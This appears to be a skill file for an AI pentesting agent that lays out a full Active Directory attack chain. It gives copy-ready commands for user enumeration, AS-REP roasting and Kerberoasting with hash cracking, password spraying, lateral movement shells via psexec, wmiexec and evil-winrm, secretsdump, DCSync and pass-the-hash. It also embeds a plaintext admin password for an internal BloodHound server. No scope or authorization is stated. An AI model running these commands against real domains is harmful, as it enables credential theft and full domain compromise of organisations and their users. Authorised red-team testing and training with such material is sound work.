---
name: ad-attack
description: "Invoke this skill for Active Directory attacks: user enumeration, password spray, AS-REP roasting, Kerberoasting, lateral movement, credential dumping. Use when the target involves a Windows domain, Domain Controller, LDAP, Kerberos, SMB, or AD-related services."
---

# ad-attack: Active Directory full attack chain

Tools: `kerbrute`, `bloodhound-python`, `ldapdomaindump`, `impacket-*` suite, `nxc`/`netexec`, `evil-winrm`, `hashcat`, `john`.

## Phase 1 — Enumeration (unauthenticated)

```bash
# Enumerate valid domain users (no password needed)
kerbrute userenum --dc <dc-ip> -d <domain.local> \
  /usr/share/wordlists/seclists/Usernames/xato-net-10-million-usernames.txt \
  -o /tmp/valid-users.txt

# AS-REP Roasting — get hash for accounts without pre-auth
impacket-GetNPUsers <domain>/ -usersfile /tmp/valid-users.txt -no-pass \
  -dc-ip <dc-ip> -outputfile /tmp/asrep-hashes.txt

# Crack AS-REP hashes
hashcat -m 18200 /tmp/asrep-hashes.txt /usr/share/wordlists/rockyou.txt
```

## Phase 2 — Initial access

```bash
# Password spray (careful: lockout policy — use once with common passwords)
kerbrute passwordspray --dc <dc-ip> -d <domain.local> \
  /tmp/valid-users.txt 'Password2024' --safe

# SMB spray with netexec
nxc smb <dc-ip> -u /tmp/valid-users.txt -p 'Password2024' --no-bruteforce --continue-on-success
```

## Phase 3 — Authenticated enumeration

```bash
# Dump LDAP structure
ldapdomaindump -u '<domain>\<user>' -p '<password>' <dc-ip> -o /tmp/ldap-dump/

# Collect BloodHound data (all methods)
bloodhound-python -u <user> -p '<pass>' -d <domain.local> \
  -dc <dc-ip> -c all -o /tmp/bloodhound/ --zip

# Kerberoasting — get service account hashes
impacket-GetUserSPNs <domain>/<user>:'<pass>' -dc-ip <dc-ip> \
  -request -outputfile /tmp/spn-hashes.txt

# Crack Kerberoast hashes
hashcat -m 13100 /tmp/spn-hashes.txt /usr/share/wordlists/rockyou.txt
```

## Phase 4 — Lateral movement

```bash
# Spray creds across subnet
nxc smb <subnet>/24 -u <user> -p '<pass>' --shares

# Remote shell via SMB (requires admin)
impacket-psexec <domain>/<user>:'<pass>'@<target>

# WMI shell (stealthier)
impacket-wmiexec <domain>/<user>:'<pass>'@<target>

# WinRM shell
evil-winrm -i <target> -u <user> -p '<pass>'
```

## Phase 5 — Credential dumping

```bash
# Dump NTLM hashes (requires admin on target)
impacket-secretsdump <domain>/<user>:'<pass>'@<target>

# DCSync (requires Domain Admin or DCSync rights)
impacket-secretsdump <domain>/<user>:'<pass>'@<dc-ip> -just-dc

# Pass-the-Hash with NTLM hash
impacket-psexec <domain>/<user>@<target> -hashes :<NTLM-hash>
```

## BloodHound CE visualization
After collecting data with bloodhound-python, upload the zip to BloodHound CE UI at http://artex-bloodhound-1:8080 (admin/artex_admin123!). Key queries:
- "Find Shortest Paths to Domain Admins"
- "Find Principals with DCSync Rights"
- "Find AS-REP Roastable Users"
- "Find Kerberoastable Users with most privileges"
